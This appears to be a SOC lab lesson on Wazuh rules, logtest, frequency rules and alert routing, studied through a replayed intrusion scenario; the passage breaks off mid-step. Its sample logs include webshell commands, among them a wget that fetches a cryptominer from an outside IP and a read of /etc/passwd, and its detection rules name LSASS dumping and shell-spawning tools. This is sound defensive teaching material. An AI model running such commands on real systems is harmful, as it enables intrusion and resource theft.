# Lesson 08 - Wazuh: rules, logtest, active response and file integrity monitoring

Splunk and Sentinel search logs *after* they are stored. Wazuh works differently: every log line goes
through a rule engine the moment it arrives, and the rules decide right away whether it becomes an alert,
how serious it is, and whether to act (block an IP, send it to the SOAR). In this lesson you read those
rules, test log lines against them, write two of your own, and watch Wazuh stop a real (containerised)
attack.

## What you'll learn

- Find Wazuh alerts in the dashboard and from Python, and read their level and ATT&CK fields
- Read Wazuh rules: parent and child rules, levels, and frequency rules that count events
- Test any log line with **logtest** before you write or deploy a rule
- Write two new rules and deploy them safely with `.\lab wazuh rules`
- See **active response** block an attacker and **FIM** catch a webshell on a live agent
- Explain exactly what Wazuh sends to the SOAR, and what happens when the SOAR is down

## Tools

- PowerShell in `C:\Users\omara\soc-lab` (every `.\lab`, `git`, `docker` and `code` command)
- The Wazuh dashboard https://localhost:8443 (`admin` / `SecretPassword`)
- The lab's Python prompt, started with `.\.venv\Scripts\python` (for `alerts()` and `logtest()`)
- VS Code, opened from PowerShell with `code` followed by a file path (the path is always given)
- Splunk Search & Reporting http://localhost:8000 (`admin` / `SocLab!2026`), time picker **All time**, for cross-checks
- Cheat sheet: [docs/cheatsheets/wazuh.md](../docs/cheatsheets/wazuh.md)

## Time

2.5-3.5 hours (the live attack in step 13 adds about 15 minutes)

## Before you start

1. Open PowerShell, go to the lab folder and start the lesson:

   ```powershell
   cd C:\Users\omara\soc-lab
   .\lab lesson start 08
   ```

   `.\lab lesson start 08` starts only the services this lesson needs (Wazuh) and stops the others to
   save memory. It also prepares the data: if Wazuh has no lab alerts yet, it replays the scenario's
   logs into Wazuh. When it is done it prints **Ready** and the URLs. Wait for **Ready**.

2. Check what is running, still in PowerShell in `C:\Users\omara\soc-lab`:

   ```powershell
   .\lab status
   ```

   You want these three lines with `Up` (the times will differ):

   ```text
     soclab-wazuh-dashboard           Up 6 hours
     soclab-wazuh-indexer             Up 6 hours
     soclab-wazuh-manager             Up 6 hours
   ```

   Steps 6, 7, 10 and 11 also run Splunk searches. If `soclab-splunk` is not in the list, start it
   with `.\lab up splunk` (it keeps its data, it only starts the container), or skip those cross-checks.

3. Check that the replayed alerts are there. Several steps use the lab's **Python prompt**. In
   PowerShell, in `C:\Users\omara\soc-lab`, type:

   ```powershell
   .\.venv\Scripts\python
   ```

   The prompt changes from `PS C:\Users\omara\soc-lab>` to `>>>`. You are now typing Python, not
   PowerShell. Type these two lines at the `>>>` prompt, pressing Enter after each:

   ```python
   from labctl.wazuh import alerts
   len(alerts({"term": {"rule.id": "100140"}}, size=1000))
   ```

   You should see `602`. (`0` means nothing was replayed yet; `1204` means the logs were replayed
   twice, and every count in this lesson doubles.) Then find out *when* the replay ran (you need this
   for the dashboard):

   ```python
   alerts({"term": {"rule.id": "100141"}}, size=1)[0]["timestamp"]
   ```

   ```text
   '2026-12-10T01:11:16.041+0000'
   ```

   Your date will differ. Leave this Python prompt open: most steps use it. To leave
   Python later, type `exit()`. If you closed it, start it again with `.\.venv\Scripts\python` from
   `C:\Users\omara\soc-lab` (Python must be started *in that folder*, or `from labctl...` fails with
   `ModuleNotFoundError`).

4. Three places to type things in this lesson. Keep them apart:
   - **PowerShell** (`PS C:\Users\omara\soc-lab>`): commands such as `.\lab wazuh rules`.
   - **Python** (`>>>`): lines such as `alerts(...)`.
   - **VS Code**: the contents of a file, such as `<rule id="100230" level="12">`. A rule is never typed
     into PowerShell; PowerShell would answer `The '<' operator is reserved for future use.`

## New words

| Word | Meaning |
|---|---|
| **HIDS** | Host-based Intrusion Detection System: it watches what happens *on a machine* (logs, files), not on the network. Wazuh is one. |
| **Agent** | The small Wazuh program installed on a monitored machine. It sends logs and file changes to the manager. |
| **Manager** | The central Wazuh server. It decodes logs, runs the rules and creates alerts. |
| **Indexer** | Wazuh's database of alerts (index pattern `wazuh-alerts-*`). The dashboard and `alerts()` read it. |
| **Decoder** | The part that cuts a raw log line into named fields (`srcip`, `srcuser`, `url`...). |
| **Rule** | A condition on the decoded fields plus a **level**. If it matches, the event becomes that rule's alert. |
| **Level** | How serious a rule is, 0 to 16. Level 0 never creates an alert. |
| **Parent / child rule** | A child rule (`<if_sid>`) is only checked after its parent matched. The most specific matching rule wins. |
| **Frequency rule** | A rule that fires when another rule matched N times in T seconds. |
| **logtest** | Wazuh's "dry run": send a log line, see the decoder, fields and final rule, without creating an alert. |
| **Active response** | An automatic action Wazuh runs when a rule fires, such as blocking an IP with the firewall. |
| **FIM** | File Integrity Monitoring: Wazuh watches folders and alerts when files are added, changed or deleted. |
| **Integration** | A script Wazuh runs to send alerts to another system (here: the lab SOAR). |
| **DQL** | Dashboards Query Language, typed into the dashboard's search bar, for example `rule.level >= 12`. |

---

### Step 1 - Find the serious alerts in the dashboard

**The idea.** Every Wazuh alert carries a **level**. An analyst starts with the highest levels, because
that is where the rule writers put attacks they are confident about. The replay sent the whole scenario
day through Wazuh, so its alerts are already waiting. One catch: a replayed alert's `timestamp` is the
moment Wazuh *received* the line (the time you replayed), not the scenario time (yesterday in the
story). The original time is still inside the log line itself.

**What we're going to do.** Log in to the dashboard, open Threat Hunting, and show only alerts of level
12 or more.

**Do it.** In your browser:

1. Open https://localhost:8443. Your browser warns about the certificate (the lab made its own). Click
   **Advanced** and continue to the site.
2. Log in as `admin` / `SecretPassword`.
3. Open the menu (the three lines, top left) and choose **Threat intelligence** → **Threat Hunting**.
   Click the **Events** tab.
4. Set the time picker (top right, the calendar) to a range that contains the replay time you printed in
   "Before you start", for example **Last 1 year**.
5. Type this into the search bar and press Enter:

```text
rule.level >= 12
```

6. Add the columns `rule.id`, `rule.level`, `agent.name` and `rule.description` (hover a field name in
   the left list and click **+** / "add").

**What you should see.** **57** hits. Sorted by `rule.id`, the distinct rules are:

```text
rule.id  rule.level  agent.name     rule.description (start)
100110   12          wazuh.manager  Office application C:\Program Files\Microsoft Office\root\Office16\EXCEL.EXE started C:\Windows\System32\cmd.exe on WS-FIN-07...
100111   14          wazuh.manager  LSASS dumped with comsvcs.dll MiniDump on WS-FIN-07.meridian.local
100112   12          wazuh.manager  Microsoft Defender disabled or excluded via PowerShell on WS-FIN-07.meridian.local
100113   12          wazuh.manager  Renamed PsExec C:\Users\Public\pe.exe executed on WS-FIN-07.meridian.local
100120   12          wazuh.manager  UAC bypass: ms-settings shell command hijacked on WS-FIN-07.meridian.local
100130   13          wazuh.manager  C:\Windows\System32\rundll32.exe opened LSASS with 0x1FFFFF on WS-FIN-07.meridian.local
100141   13          wazuh.manager  DNS tunnelling: 20+ long-label DNS queries in 2 minutes from SRV-FILE-01.meridian.local
100150   12          wazuh.manager  CN=svc_bkp,CN=Users,DC=meridian,DC=local added to Domain Admins by m.reyes
100151   12          wazuh.manager  Security audit log cleared on SRV-FILE-01.meridian.local
100210   12          wazuh.manager  Webshell command via /uploads/img.php?c=cat%20/etc/passwd from 198.51.100.23
40112    12          wazuh.manager  Multiple authentication failures followed by a success.
100220   12          web01-live     Webshell suspected: new script /var/www/html/uploads/shell.php created in the web upload folder
```

`100220` / `web01-live` only appears if someone already ran the live attack of step 13 on this lab.

**What just happened.** Each custom rule (IDs 1001xx/1002xx) points to one moment of the three
intrusions. Read the host or IP out of the description:

| Rule | Level | What / where |
|---|---|---|
| 100110 | 12 | EXCEL.EXE started cmd.exe on WS-FIN-07 (the phishing macro) |
| 100111 | 14 | LSASS dumped with comsvcs.dll MiniDump on WS-FIN-07 (the cmd.exe and the rundll32 event, so 2 alerts) |
| 100112 | 12 | Defender disabled / excluded via PowerShell on WS-FIN-07 |
| 100113 | 12 | Renamed PsExec `C:\Users\Public\pe.exe` on WS-FIN-07 |
| 100120 | 12 | ms-settings UAC-bypass registry writes on WS-FIN-07 (2 values, 2 alerts) |
| 100130 | 13 | rundll32 opened LSASS with access 0x1FFFFF on WS-FIN-07 |
| 100141 | 13 | DNS tunnelling burst from SRV-FILE-01 (34 alerts) |
| 100150 | 12 | svc_bkp added to Domain Admins by m.reyes (on DC01) |
| 100151 | 12 | Security log cleared on SRV-FILE-01 |
| 100210 | 12 | 10 webshell commands from 198.51.100.23 against WEB-01 |
| 40112 (built-in) | 12 | SSH failures followed by a success, 198.51.100.23 logged in as `deploy` |

`agent.name: wazuh.manager` means the manager read these logs itself (the replay writes into files the
manager watches). In a real network each line would come from the agent on that host.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| Threat Hunting → Events | The alert list, reading the index pattern `wazuh-alerts-*`. |
| Time picker **Last 1 year** | Only alerts *received* in that range are searched. Replayed alerts carry the replay time. |
| `rule.level` | The level field of every alert. |
| `>= 12` | DQL range comparison: 12 or more. |
| Columns `rule.id`, `agent.name` | Which rule fired, and which machine (agent) sent the event. |

**How this leads to the next step.** A dashboard is good for looking, but you cannot paste a dashboard
into a report or a test. Next you ask the same question from Python and open one alert completely.

---

### Step 2 - The same alerts from Python, and the ATT&CK fields

**The idea.** The dashboard reads the indexer, and so can you: the lab's `alerts()` function sends a
query to the indexer and gives back the alerts as Python dictionaries. Each alert has a `rule.mitre`
section, copied from the rule's `<mitre>` element, with the ATT&CK technique IDs, names and tactics.

**What we're going to do.** Count the level 12+ alerts per rule, then print the ATT&CK section of two
alerts: one from a lab rule and one from Wazuh's own ruleset.

**Do it.** At the Python `>>>` prompt (from "Before you start"). After the line that starts with `for`,
press Enter a second time on the empty `...` line:

```python
from collections import Counter
high = alerts({"range": {"rule.level": {"gte": 12}}}, size=500)
len(high)
Counter(a["rule"]["id"] for a in high)
a = alerts({"term": {"rule.id": "100110"}})[0]
a["rule"]["mitre"]
alerts({"term": {"rule.id": "40112"}})[0]["rule"]["mitre"]
```

**What you should see.**

```text
>>> len(high)
57
>>> Counter(a["rule"]["id"] for a in high)
Counter({'100141': 34, '100210': 10, '100220': 2, '100111': 2, '100120': 2, '100151': 1, '100150': 1, '100113': 1, '100130': 1, '100112': 1, '100110': 1, '40112': 1})
>>> a["rule"]["mitre"]
{'technique': ['Malicious File', 'Spearphishing Attachment'], 'id': ['T1204.002', 'T1566.001'], 'tactic': ['Execution', 'Initial Access']}
>>> alerts({"term": {"rule.id": "40112"}})[0]["rule"]["mitre"]
{'technique': ['Valid Accounts', 'Brute Force'], 'id': ['T1078', 'T1110'], 'tactic': ['Defense Evasion', 'Persistence', 'Privilege Escalation', 'Initial Access', 'Credential Access']}
```

(Without the live attack of step 13 you get 55 and no `'100220'` entry.)

**What just happened.** The numbers match the dashboard: 57 alerts, 12 distinct rules. In the dashboard
you find the same thing by expanding one alert (the arrow at the start of the row) and scrolling to
`rule.mitre.id`, `rule.mitre.tactic` and `rule.mitre.technique`.

The lab rule 100110 only lists technique IDs in its `<mitre>` element; Wazuh fills in the names and
tactics. Now look at the built-in rule 40112: its tactic list still says **Defense Evasion**. ATT&CK v18
split that tactic into **Stealth** and **Defense Impairment** (lesson 11). Wazuh's built-in ruleset has
not caught up yet, so when you write a report, say which ATT&CK version you use.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `from collections import Counter` | Load Python's counting helper. |
| `alerts(query, size=500)` | Ask the indexer for up to 500 alerts that match `query`, newest first. |
| `{"range": {"rule.level": {"gte": 12}}}` | The query: `rule.level` greater than or equal (`gte`) to 12. Same as the DQL `rule.level >= 12`. |
| `len(high)` | How many alerts came back. |
| `Counter(a["rule"]["id"] for a in high)` | For each alert `a`, take its rule ID, and count how often each ID occurs. |
| `{"term": {"rule.id": "100110"}}` | Exact match on one rule ID. The ID is text, so it is in quotes. |
| `[0]` | The first (newest) alert of the list. |
| `["rule"]["mitre"]` | Open the `rule` part of the alert, then its `mitre` part. |

**How this leads to the next step.** You saw levels 12, 13 and 14, and in "Before you start" a level 5
rule. What do the numbers mean, and which of them reach the SOAR?

---

### Step 3 - What the levels mean, and which ones reach the SOAR

**The idea.** A level is a promise from the rule writer: "this is how sure and how serious I am". The
same scale is used by every rule, so the levels let you sort, page and automate. In this lab, any alert
of level 10 or more is also pushed to the SOAR by an **integration**, which is configured in the manager's
main configuration file.

**What we're going to do.** Learn the level scale, then find the integration block and its threshold.

**Do it.** In PowerShell, in `C:\Users\omara\soc-lab`:

```powershell
Select-String -Path stacks\wazuh\config\wazuh_cluster\wazuh_manager.conf -Pattern "<integration>" -Context 0,5
```

**What you should see.**

```text
> stacks\wazuh\config\wazuh_cluster\wazuh_manager.conf:332:  <integration>
  stacks\wazuh\config\wazuh_cluster\wazuh_manager.conf:333:    <name>custom-soclab-soar</name>
  stacks\wazuh\config\wazuh_cluster\wazuh_manager.conf:334:    <hook_url>http://host.docker.internal:5000/webhook/wazuh</hook_url>
  stacks\wazuh\config\wazuh_cluster\wazuh_manager.conf:335:    <level>10</level>
  stacks\wazuh\config\wazuh_cluster\wazuh_manager.conf:336:    <alert_format>json</alert_format>
  stacks\wazuh\config\wazuh_cluster\wazuh_manager.conf:337:  </integration>
```

**What just happened.** The levels, in practice:

| Level | Meaning in practice |
|---|---|
| **0** | No alert at all. Used for parent (grouping) rules and to silence noise. |
| **3-5** | Low value: successful logins, a single failure, information. Kept for searching, nobody is paged. |
| **10** | "High importance": many failures, brute force. In this lab, the first level that goes to the SOAR. |
| **12+** | High-confidence attack activity. 15 and 16 are kept for severe attacks. |

Line 335 is the threshold: `<level>10</level>` sends every alert of level **10 or more** to the script
`custom-soclab-soar`, which posts it to `hook_url` (the SOAR on your PC, seen from inside Docker as
`host.docker.internal`). So the level 12-14 alerts of step 1 reach the SOAR; the 602 level-5 DNS alerts
do not.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `Select-String` | PowerShell's "find text in a file". |
| `-Path stacks\wazuh\config\wazuh_cluster\wazuh_manager.conf` | The manager's configuration (`ossec.conf` inside the container). |
| `-Pattern "<integration>"` | The text to find. Inside quotes, `<` is just a character. |
| `-Context 0,5` | Also print 0 lines before and 5 lines after each match. |
| `<name>custom-soclab-soar</name>` (in the file) | Which integration script to run. |
| `<hook_url>` | Where the script sends the alert. |
| `<level>10</level>` | Minimum rule level that triggers the integration. |
| `<alert_format>json</alert_format>` | Hand the alert to the script as JSON. |

**How this leads to the next step.** You know what a level means. Now look at how the lab's rules decide
*which* level an event gets, starting with the three rules at the top of the file, which are level 0.

---

### Step 4 - Parent rules: 100100, 100101 and 100102

**The idea.** Wazuh rules form a tree. A **child** rule names its **parent** with `<if_sid>`, and is only
checked when the parent matched. Parents are often level 0: they never alert, they just sort events into
families ("this is a Windows event", "this is Sysmon"), so the specific rules below them are only checked
against the right kind of event. That is faster and prevents accidental matches.

**What we're going to do.** Open the lab's rule file and read the first three rules.

**Do it.** In PowerShell, in `C:\Users\omara\soc-lab`:

```powershell
code detections\wazuh\local_rules.xml
```

VS Code opens the file. Look at lines 6-24 (only read, do not change anything yet):

```xml
<group name="soclab,windows,">

  <rule id="100100" level="0">
    <decoded_as>json</decoded_as>
    <field name="win.system.channel">\.+</field>
    <description>SOC lab: Windows event ($(win.system.channel) $(win.system.eventID))</description>
  </rule>

  <rule id="100101" level="0">
    <if_sid>100100</if_sid>
    <field name="win.system.channel">^Microsoft-Windows-Sysmon/Operational$</field>
    <description>SOC lab: Sysmon event $(win.system.eventID)</description>
  </rule>

  <rule id="100102" level="0">
    <if_sid>100100</if_sid>
    <field name="win.system.channel">^Security$</field>
    <description>SOC lab: Windows Security event $(win.system.eventID)</description>
  </rule>
```

**What you should see.** The file in a VS Code tab. The `<group ...>` line is line 6, rule 100100
starts on line 8.

**What just happened.**

- **100100** matches any event that the **JSON decoder** produced *and* that has a `win.system.channel`
  field: in plain words, "this is a Windows event". Level 0, so it never alerts. It exists to be a parent.
- **100101** and **100102** are children of 100100 (`<if_sid>100100</if_sid>`). They narrow it to the
  **Sysmon** channel and the **Security** channel. Also level 0.
- Every Sysmon rule further down (100110-100141) hangs under 100101, and every Security rule
  (100150-100152) under 100102. Wazuh only evaluates Sysmon rules for Sysmon events.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `code detections\wazuh\local_rules.xml` | Open the lab's custom Wazuh rules in VS Code. |
| `<group name="soclab,windows,">` | Wraps rules; every rule inside gets the groups `soclab` and `windows` (handy as a dashboard filter). |
| `<rule id="100100" level="0">` | A rule with a unique ID (custom rules use 100000+) and level 0 = no alert. |
| `<decoded_as>json</decoded_as>` | Only events the JSON decoder handled. |
| `<field name="win.system.channel">\.+</field>` | The field must exist and contain at least one character. |
| `<if_sid>100100</if_sid>` | Child of rule 100100: only checked after 100100 matched. |
| `^Microsoft-Windows-Sysmon/Operational$` | Regex: the *whole* value (`^` start, `$` end) is exactly the Sysmon channel name. |
| `$(win.system.eventID)` | In a description: replaced by the field's value in the alert. |

**How this leads to the next step.** The parents only sort. The rule that actually caught the phishing
macro, 100110, sits right below them.

---

### Step 5 - Read rule 100110 field by field

**The idea.** A Wazuh rule can test several fields at once. Every condition inside one rule must be true
(they are **ANDed**). Regex conditions can be made case-insensitive, because Windows paths come in any
case (`EXCEL.EXE`, `excel.exe`).

**What we're going to do.** Read rule 100110, which fired once in step 1 for EXCEL.EXE starting cmd.exe.

**Do it.** In VS Code, in the same file, go to line 27 (Ctrl+G, type `27`, Enter):

```xml
  <rule id="100110" level="12">
    <if_sid>100101</if_sid>
    <field name="win.system.eventID">^1$</field>
    <field name="win.eventdata.parentImage" type="pcre2">(?i)\\(excel|winword|powerpnt|outlook)\.exe$</field>
    <field name="win.eventdata.image" type="pcre2">(?i)\\(cmd|powershell|pwsh|wscript|cscript|mshta|rundll32)\.exe$</field>
    <description>Office application $(win.eventdata.parentImage) started $(win.eventdata.image) on $(win.system.computer)</description>
    <mitre><id>T1204.002</id><id>T1566.001</id></mitre>
    <group>execution,phishing,</group>
  </rule>
```

**What you should see.** The rule above, lines 27-35.

**What just happened.** Read it as one sentence: "For a **Sysmon** event (parent 100101) with **event ID 1**
(process created), whose **parent process** path ends in an Office program and whose **new process** path
ends in a shell or script host, raise a **level 12** alert." In step 1 that matched exactly once:
`EXCEL.EXE` → `cmd.exe` on WS-FIN-07.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `<rule id="100110" level="12">` | Rule 100110; an alert of level 12 when it matches. |
| `<if_sid>100101</if_sid>` | Only checked for Sysmon events (step 4). |
| `<field name="win.system.eventID">^1$</field>` | The event ID must be exactly `1` (Sysmon process creation). `^1$` stops `10`, `11`, `13` from matching. |
| `<field name="win.eventdata.parentImage" type="pcre2">` | A condition on the parent process path, written as a PCRE2 regex. |
| `(?i)` | Regex flag: case-insensitive. |
| `\\` | A literal backslash (the one before the file name). |
| `(excel\|winword\|powerpnt\|outlook)` | Any one of these names (`\|` = or). |
| `\.exe$` | Followed by `.exe` at the very end of the path. |
| `<field name="win.eventdata.image" ...>` | The same idea for the new process: cmd, powershell, pwsh, wscript, cscript, mshta or rundll32. |
| All `<field>` lines together | ANDed: every one must match. |
| `<description>... $(win.eventdata.parentImage) ...</description>` | The alert text. Each `$(field)` is replaced by that field's value. |
| `<mitre><id>T1204.002</id><id>T1566.001</id></mitre>` | ATT&CK techniques copied into `rule.mitre` (step 2): Malicious File, Spearphishing Attachment. |
| `<group>execution,phishing,</group>` | Extra group names for this rule (end with a comma). |

**How this leads to the next step.** 100110 looks at one event at a time. Some attacks only show up when
you *count* events, like the DNS tunnel. Wazuh has a rule type for that.

---

### Step 6 - Frequency rules: 100140 and 100141

**The idea.** One DNS query with a very long, random-looking name is suspicious (level 5). Twenty of them
from the same computer within two minutes is a data-exfiltration channel (level 13). A **frequency rule**
expresses that: "fire when rule X matched N times in T seconds, with the same value in field F". When it
fires, the event that completed the count is reported as the frequency rule instead of the single rule.

**What we're going to do.** Read the two rules, count how often each fired, and check the total in Splunk.

**Do it.** In VS Code, the same file, lines 106-120 (Ctrl+G, `106`):

```xml
  <rule id="100140" level="5">
    <if_sid>100101</if_sid>
    <field name="win.system.eventID">^22$</field>
    <field name="win.eventdata.queryName" type="pcre2">^[a-z2-7]{40,}\.</field>
    <description>DNS query with a very long base32 label from $(win.system.computer)</description>
    <mitre><id>T1048.003</id></mitre>
  </rule>

  <rule id="100141" level="13" frequency="20" timeframe="120">
    <if_matched_sid>100140</if_matched_sid>
    <same_field>win.system.computer</same_field>
    <description>DNS tunnelling: 20+ long-label DNS queries in 2 minutes from $(win.system.computer)</description>
    <mitre><id>T1048.003</id><id>T1071.004</id></mitre>
    <group>exfiltration,</group>
  </rule>
```

Then at the Python `>>>` prompt:

```python
len(alerts({"term": {"rule.id": "100140"}}, size=1000))
len(alerts({"term": {"rule.id": "100141"}}, size=1000))
```

Then in the Splunk search bar (time picker **All time**):

```spl
index=sysmon EventID=22 QueryName="*.t.exfil-dns.test"
| stats count by Computer Image
```
<!-- expect: SRV-FILE-01.meridian.local; 636 -->

**What you should see.**

```text
>>> len(alerts({"term": {"rule.id": "100140"}}, size=1000))
602
>>> len(alerts({"term": {"rule.id": "100141"}}, size=1000))
34
```

```text
Computer                    Image                                                      count
--------------------------  ---------------------------------------------------------  -----
SRV-FILE-01.meridian.local  C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe  636
```

**What just happened.** 602 + 34 = **636**, exactly the number of DNS-tunnel queries Splunk finds, all
from PowerShell on SRV-FILE-01. Every long-label query becomes *either* a 100140 alert *or* a 100141
alert, never both: when the 20th matching event arrives within 120 seconds, *that* event is reported as
100141, and the counter starts again. 636 queries in bursts of about 19-20 gives 34 frequency alerts.
The 34 level-13 alerts reach the SOAR (level 10+), where they are grouped into one case.

What would happen **without** `<same_field>`? The 20 events would be counted across *all* computers.
Twenty long-label queries from twenty different hosts in two minutes would also fire. That is a
different and much noisier detection. `same_field win.system.computer` makes it "20 from one computer".

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `^22$` | Sysmon event 22 = DNS query. |
| `^[a-z2-7]{40,}\.` | The name starts with 40 or more characters from the base32 alphabet (a-z, 2-7), then a dot. Normal host names are much shorter. |
| `frequency="20"` | Fire when the condition has been met 20 times... |
| `timeframe="120"` | ...within 120 seconds. |
| `<if_matched_sid>100140</if_matched_sid>` | The thing being counted: earlier matches of rule 100140. (`if_sid` would mean "child of"; `if_matched_sid` means "count previous matches of".) |
| `<same_field>win.system.computer</same_field>` | Count separately per computer. |
| `index=sysmon EventID=22` (SPL) | Sysmon DNS events in Splunk. |
| `QueryName="*.t.exfil-dns.test"` | Only names under the tunnel domain. |
| `\| stats count by Computer Image` | One row per computer and program, with the number of queries. |

**How this leads to the next step.** The lab wrote custom rules for Windows. For the SSH brute force
against WEB-01 there is no custom rule at all. Wazuh's built-in rules already cover it.

---

### Step 7 - SSH brute force: the built-in rules already do it

**The idea.** Wazuh ships with thousands of rules. Before you write one, check what the built-in ruleset
already does with those log lines. For SSH it has a whole chain: single failures, "brute force"
frequency rules, a success rule, and "failures followed by a success".

**What we're going to do.** Count the Wazuh alerts for the attacker IP 198.51.100.23 in the SSH log, open
the one that matters, and confirm the story in Splunk.

**Do it.** At the Python `>>>` prompt:

```python
ssh = alerts({"bool": {"filter": [{"term": {"data.srcip": "198.51.100.23"}}, {"term": {"location": "/var/log/lab/auth.log"}}]}}, size=2000)
Counter((a["rule"]["id"], a["rule"]["level"]) for a in ssh)
win = alerts({"term": {"rule.id": "40112"}})[0]
win["data"]
win["full_log"]
```

Then in the Splunk search bar (All time), first the totals:

```spl
index=linux sourcetype=linux_secure src=198.51.100.23
| stats count(eval(action="failure")) AS failures count(eval(action="success")) AS successes dc(user) AS users_tried values(user) AS users by src
```
<!-- expect: 198.51.100.23; 411; deploy -->

then the successful login:

```spl
index=linux sourcetype=linux_secure "Accepted" src=198.51.100.23
| table _time user src src_port auth_method
```
<!-- expect: deploy; 51233; password -->

**What you should see.**

```text
>>> Counter((a["rule"]["id"], a["rule"]["level"]) for a in ssh)
Counter({('5710', 5): 303, ('5760', 5): 258, ('40112', 12): 1, ('5763', 10): 1, ('5712', 10): 1})
>>> win["data"]
{'srcip': '198.51.100.23', 'dstuser': 'deploy', 'srcport': '51233'}
>>> win["full_log"]
'Dec  9 02:06:31 web-01 sshd[61300]: Accepted password for deploy from 198.51.100.23 port 51233 ssh2'
```

```text
src            failures  successes  users_tried  users
-------------  --------  ---------  -----------  -----------------------------------------------------
198.51.100.23  411       1          7            admin deploy git oracle root test ubuntu
```

```text
_time                          user    src            src_port  auth_method
-----------------------------  ------  -------------  --------  -----------
2026-12-09T02:06:31.203+00:00  deploy  198.51.100.23  51233     password
```

**What just happened.** The built-in rules that fired for 198.51.100.23:

| Rule | Level | Meaning |
|---|---|---|
| 5710 | 5 | Attempt to log in with a user that does not exist (`Invalid user git`...) |
| 5760 | 5 | Authentication failed (`Failed password for root`...) |
| 5712 / 5763 | 10 | Brute force: 8 failures in a short time. These two trigger the active response (step 12). |
| 5715 | 3 | Authentication success. The success line matched 5715 first... |
| 40112 | 12 | ...and then 40112 "Multiple authentication failures followed by a success" took over, so the alert you see is 40112. |

40112 is the alert that tells you the brute force **succeeded**: user **deploy**, from
**198.51.100.23**, source port **51233**. Splunk agrees: 411 failures, then 1 success with a password.

Writing your own rule for this would only duplicate 40112. That is why the habit is: run the line through
logtest first and see what Wazuh already does (next two steps).

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `{"bool": {"filter": [A, B]}}` | Both conditions A and B must be true. |
| `{"term": {"data.srcip": "198.51.100.23"}}` | The decoded source IP is the attacker. |
| `{"term": {"location": "/var/log/lab/auth.log"}}` | Only alerts from the replayed SSH log (not the web log, which also has this IP). |
| `size=2000` | Up to 2000 alerts (there are 564). |
| `Counter((id, level) for a in ssh)` | Count alerts per (rule ID, level) pair. |
| `win["data"]` / `win["full_log"]` | The decoded fields and the original log line of the 40112 alert. |
| `count(eval(action="failure")) AS failures` (SPL) | Count only the events whose `action` is `failure`, name the column `failures`. |
| `dc(user)` / `values(user)` | Number of distinct user names / the list of them. |
| `"Accepted"` | Raw text search: the sshd word for a successful login. |
| `\| table _time user src src_port auth_method` | Show only these columns. |

**How this leads to the next step.** You have seen what Wazuh made of lines that were *already*
replayed. To try a line *before* it arrives, use logtest.

---

### Step 8 - logtest a whole file

**The idea.** **logtest** runs log lines through the live decoders and rules and tells you what *would*
happen, without creating alerts. The lab wraps it in `.\lab wazuh logtest`, which sends the first 200 lines
of a file and prints the ones that reach level 5 or more.

**What we're going to do.** Test the first 200 lines of the scenario's nginx access log.

**Do it.** In PowerShell, in `C:\Users\omara\soc-lab` (if you are at the `>>>` prompt, open a second
PowerShell window and `cd C:\Users\omara\soc-lab` first). It sends the lines one by one and takes
**3-5 minutes**; let it finish:

```powershell
.\lab wazuh logtest --file data\out\wazuh\nginx-access.log
```

**What you should see.** About 290 lines of output (two per alert). It starts with the Nikto scan and later
reaches the webshell (trimmed):

```text
[ 6] 100211 Nikto web vulnerability scanner from 198.51.100.200
      198.51.100.200 - - [09/Dec/2026:01:10:04 +0000] "GET /admin HTTP/1.1" 404 162 "-" "Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:000003)"
[ 6] 100211 Nikto web vulnerability scanner from 198.51.100.200
      198.51.100.200 - - [09/Dec/2026:01:10:04 +0000] "GET /.env HTTP/1.1" 404 162 "-" "Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:000003)"
...
[12] 100210 Webshell command via /uploads/img.php?c=id from 198.51.100.23
      198.51.100.23 - - [09/Dec/2026:02:15:09 +0000] "GET /uploads/img.php?c=id HTTP/1.1" 200 1700 "-" "python-requests/2.31.0"
[12] 100210 Webshell command via /uploads/img.php?c=uname%20-a from 198.51.100.23
      198.51.100.23 - - [09/Dec/2026:02:17:23 +0000] "GET /uploads/img.php?c=uname%20-a HTTP/1.1" 200 1620 "-" "python-requests/2.31.0"
...
[12] 100210 Webshell command via /uploads/img.php?c=wget%20-q%20http%3A//203.0.113.80/xmrig%20-O%20/tmp/.x from 198.51.100.23
...
[ 5]  31101 Web server 400 error code.
      86.64.45.73 - - [09/Dec/2026:03:16:58 +0000] "GET /old-quote-form HTTP/1.1" 404 158 "-" "Mozilla/5.0 (Linux; Android 14; Pixel 8) ...
```

**What just happened.** Each pair of lines is `[level] rule-id description`, then the log line that caused
it. The Nikto scanner (rule 100211, level 6) fills the start of the file, then the ten webshell commands
(100210, level 12), then ordinary 404s (built-in 31101, level 5). Lines below level 5 (normal page views)
are not printed. Nothing was stored: logtest is a dry run.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `.\lab wazuh logtest` | Send lines to the manager's logtest API and print the results. |
| `--file data\out\wazuh\nginx-access.log` | Which file. The scenario generator wrote it; the replay used the same file. |
| (automatic) log format | `apache` for files with `nginx` in the name, `json` for `.json`, otherwise `syslog`. |
| (automatic) first 200 lines | Only the first 200 lines are sent. |
| `[12] 100210 ...` | Level 12, rule 100210, the rule's description with `$(url)` and `$(srcip)` filled in. |

**How this leads to the next step.** The file view only shows the final rule. To *write* a rule you also
need the decoder's name and the exact field names, so send single lines and look at everything.

---

### Step 9 - logtest one line, and read the decoded fields

**The idea.** A rule can only use fields the decoder produced. logtest shows you the decoder name and
every field it extracted. With the field names you can write a rule on `command` or `url` instead of
regex-matching the raw text.

**What we're going to do.** Send one webshell line and one sudo line (both from the scenario) through
logtest and read the decoder, the fields and the rule.

**Do it.** At the Python `>>>` prompt. Paste each line separately; the two log lines are copied from
`data\out\wazuh\nginx-access.log` and `data\out\wazuh\auth.log`:

```python
from labctl.wazuh import logtest
web = '198.51.100.23 - - [09/Dec/2026:02:26:10 +0000] "GET /uploads/img.php?c=wget%20-q%20http%3A//203.0.113.80/xmrig%20-O%20/tmp/.x HTTP/1.1" 200 1174 "-" "python-requests/2.31.0"'
